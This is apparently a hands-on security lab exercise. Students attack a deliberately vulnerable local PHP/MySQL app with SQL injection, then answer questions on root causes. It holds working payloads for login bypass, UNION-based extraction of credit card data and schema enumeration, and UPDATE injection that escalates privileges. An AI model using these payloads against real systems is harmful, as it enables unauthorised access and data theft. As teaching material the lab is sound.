# Exercise 01 — Explore the Vulnerable App

**Goal:** Understand what SQL injection looks like from an attacker's perspective.

## Setup

```bash
cd ~/Desktop/devops
docker compose up -d --build
# Wait ~15s for MySQL to initialize, then:
# Vulnerable app → http://localhost:8080
# Secure app     → http://localhost:8081
```

---

## Part A — Auth Bypass (login.php)

Open **http://localhost:8080/login.php**

### Attack 1 — Bypass all credentials
| Field    | Value            |
|----------|-----------------|
| Username | `' OR '1'='1`   |
| Password | `anything`       |

**What happens?** The SQL becomes:
```sql
SELECT * FROM users WHERE username = '' OR '1'='1' AND password = 'anything'
```
Since `'1'='1'` is always true, the query returns all rows and logs you in as the first user.

### Attack 2 — Target a specific user
| Field    | Value      |
|----------|-----------|
| Username | `admin'--` |
| Password | `wrong`    |

**What happens?** The SQL becomes:
```sql
SELECT * FROM users WHERE username = 'admin'--' AND password = 'wrong'
```
The `--` starts a SQL comment, so the password check is never evaluated.

**Question:** Which exact lines in `lab-vulnerable/login.php` cause this? Write them down.

---

## Part B — Data Exfiltration (search.php)

Open **http://localhost:8080/search.php**

### Attack 3 — Normal search
URL: `http://localhost:8080/search.php?q=alice`
→ Returns alice's row. Normal behavior.

### Attack 4 — UNION injection to steal credit card data
URL:
```
http://localhost:8080/search.php?q=%25' UNION SELECT 1,number,expiry FROM credit_cards--
```
(Note: `%25` is URL-encoded `%`, needed because the URL bar encodes `%` to `%25`)

Or paste directly into the search box:
```
%' UNION SELECT 1,number,expiry FROM credit_cards--
```

**What happens?** The attacker appended a second SELECT that reads from `credit_cards`. Because both SELECTs return 3 columns, MySQL happily merges the results.

### Attack 5 — Enumerate the database schema
Search box:
```
%' UNION SELECT table_name,table_schema,3 FROM information_schema.tables--
```

**Question:** How many tables can you enumerate? What sensitive information do you find?

---

## Part C — Privilege Escalation (profile.php)

Open **http://localhost:8080/profile.php**

### Attack 6 — Escalate to admin via UPDATE injection
| Field | Value                                      |
|-------|--------------------------------------------|
| ID    | `2`                                        |
| Email | `x', role='admin' WHERE id=2-- `           |

**What happens?** The SQL becomes:
```sql
UPDATE users SET email = 'x', role='admin' WHERE id=2--' WHERE id = 2
```
Alice is now an admin. Refresh the page — check the role column.

### Reset the database
```bash
docker compose down -v && docker compose up -d
```

---

## Summary Questions

1. What is the root cause of all three vulnerabilities?
2. Why does `' OR '1'='1` work even though it looks like it should be a syntax error?
3. What two things would you change first in `lab-vulnerable/login.php`?
